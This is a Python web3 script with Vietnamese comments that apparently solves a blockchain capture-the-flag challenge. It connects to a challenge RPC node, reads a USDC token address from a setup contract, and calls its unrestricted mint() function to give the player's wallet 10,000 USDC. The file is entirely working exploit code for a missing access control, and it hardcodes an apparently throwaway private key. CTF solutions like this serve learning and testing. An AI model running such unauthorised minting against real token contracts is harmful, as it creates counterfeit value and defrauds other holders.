from web3 import Web3

RPC_B = "http://challenge.ara-its.id:57254/anvil/a350fedc-45d8-46b4-8c20-d09130bebbac/2"
SETUP_ADDRESS = "0x579E92CEc45c6CaF4C55a1db82a1891E0c8aFd9D"
PLAYER_PK = "0xc15d20ea185eb295c736901039e4d96aa687b39f78e90deb403e62913fbef094"

def solve():
    # Kết nối Web3
    w3 = Web3(Web3.HTTPProvider(RPC_B))
    
    # Dự phòng: Nếu https không được, tự động tụt xuống http
    if not w3.is_connected():
        print("[-] Không kết nối được https, đang thử http...")
        w3 = Web3(Web3.HTTPProvider(RPC_B.replace("https", "http")))
        if not w3.is_connected():
            print("[-] Vẫn không thể kết nối tới RPC! Bạn kiểm tra xem link đã chết/hết hạn chưa nhé.")
            return

    print("[+] Đã kết nối thành công tới Chain B!")

    account = w3.eth.account.from_key(PLAYER_PK)
    player_address = account.address
    print(f"[+] Địa chỉ ví của bạn: {player_address}")

    # =======================================================
    # BƯỚC 1: LẤY ĐỊA CHỈ USDC TỪ BRIDGEMINT
    # =======================================================
    setup_abi = [
        {
            "inputs": [],
            "name": "usdc",
            "outputs":[{"internalType": "contract IERC20", "name": "", "type": "address"}],
            "stateMutability": "view",
            "type": "function"
        }
    ]
    setup_contract = w3.eth.contract(address=w3.to_checksum_address(SETUP_ADDRESS), abi=setup_abi)
    
    usdc_address = setup_contract.functions.usdc().call()
    print(f"[+] Đã tìm ra địa chỉ USDC thật sự: {usdc_address}")

    # =======================================================
    # BƯỚC 2: GỌI HÀM MINT() ĐỂ IN TIỀN
    # =======================================================
    usdc_abi = [
        {
            "inputs":[
                {"internalType": "address", "name": "to", "type": "address"},
                {"internalType": "uint256", "name": "amount", "type": "uint256"}
            ],
            "name": "mint",
            "outputs":[],
            "stateMutability": "nonpayable",
            "type": "function"
        }
    ]

    usdc_contract = w3.eth.contract(address=w3.to_checksum_address(usdc_address), abi=usdc_abi)

    amount_to_mint = 10000 * (10**6)
    print(f"[*] Đang đúc (mint) {amount_to_mint / 10**6} USDC cho ví {player_address}...")

    tx = usdc_contract.functions.mint(player_address, amount_to_mint).build_transaction({
        'from': player_address,
        'nonce': w3.eth.get_transaction_count(player_address),
        'gas': 200000,
        'gasPrice': w3.eth.gas_price
    })

    signed_tx = account.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
    print(f"[*] Đã gửi giao dịch! Tx Hash: {tx_hash.hex()}")

    print("[*] Đang chờ mạng lưới xác nhận...")
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    
    if receipt.status == 1:
        print("[+] Thành công! Bạn đã in đủ tiền.")
        print("[+] Hãy quay lại web CTF, click Get Flag / Check Solve nha!")
    else:
        print("[-] Giao dịch thất bại! Có lỗi xảy ra.")

if __name__ == "__main__":
    solve()